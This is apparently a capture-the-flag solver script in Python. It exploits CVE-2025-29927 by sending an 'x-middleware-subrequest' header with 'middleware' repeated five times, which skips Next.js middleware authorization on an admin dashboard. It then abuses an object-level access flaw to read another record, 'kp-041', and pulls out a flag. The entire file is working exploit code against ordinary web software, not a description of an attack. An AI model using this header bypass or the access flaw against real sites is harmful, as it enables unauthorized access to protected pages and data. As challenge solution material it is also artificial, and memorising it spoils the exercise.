#!/usr/bin/env python3
"""Open the archive via CVE-2025-29927, then read KP-041 through its object-level flaw."""
import argparse
import re
import secrets
from http.cookiejar import CookieJar
from urllib.parse import urlencode
from urllib.request import HTTPCookieProcessor, Request, build_opener

FLAG_RE = re.compile(r'DataCity\{[0-9A-Za-z_]+\}')
BYPASS = ':'.join(['middleware'] * 5)


def solve(base):
    client = build_opener(HTTPCookieProcessor(CookieJar()))
    credentials = urlencode({'login': 'reader_' + secrets.token_hex(5), 'password': secrets.token_hex(12)}).encode()
    with client.open(base + '/api/session', credentials, timeout=15) as response:
        response.read()
    with client.open(base + '/dashboard/receipts/own/original', timeout=15) as response:
        own = response.read().decode()
    if 'КП-102' not in own:
        raise RuntimeError('The ordinary original-receipt flow is unavailable')
    request = Request(base + '/dashboard/admin', headers={'x-middleware-subrequest': BYPASS})
    with client.open(request, timeout=15) as response:
        archive = response.read().decode()
    if 'Запросить оригинал' not in archive or FLAG_RE.search(archive):
        raise RuntimeError('Archive shell must list the record without disclosing its code')
    request = Request(base + '/dashboard/admin/original/kp-041', headers={'x-middleware-subrequest': BYPASS})
    with client.open(request, timeout=15) as response:
        original = response.read().decode()
    match = FLAG_RE.search(original)
    if not match:
        raise RuntimeError('The original did not disclose a control code')
    return match.group(0)


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('base_url')
    print(solve(parser.parse_args().base_url.rstrip('/')))
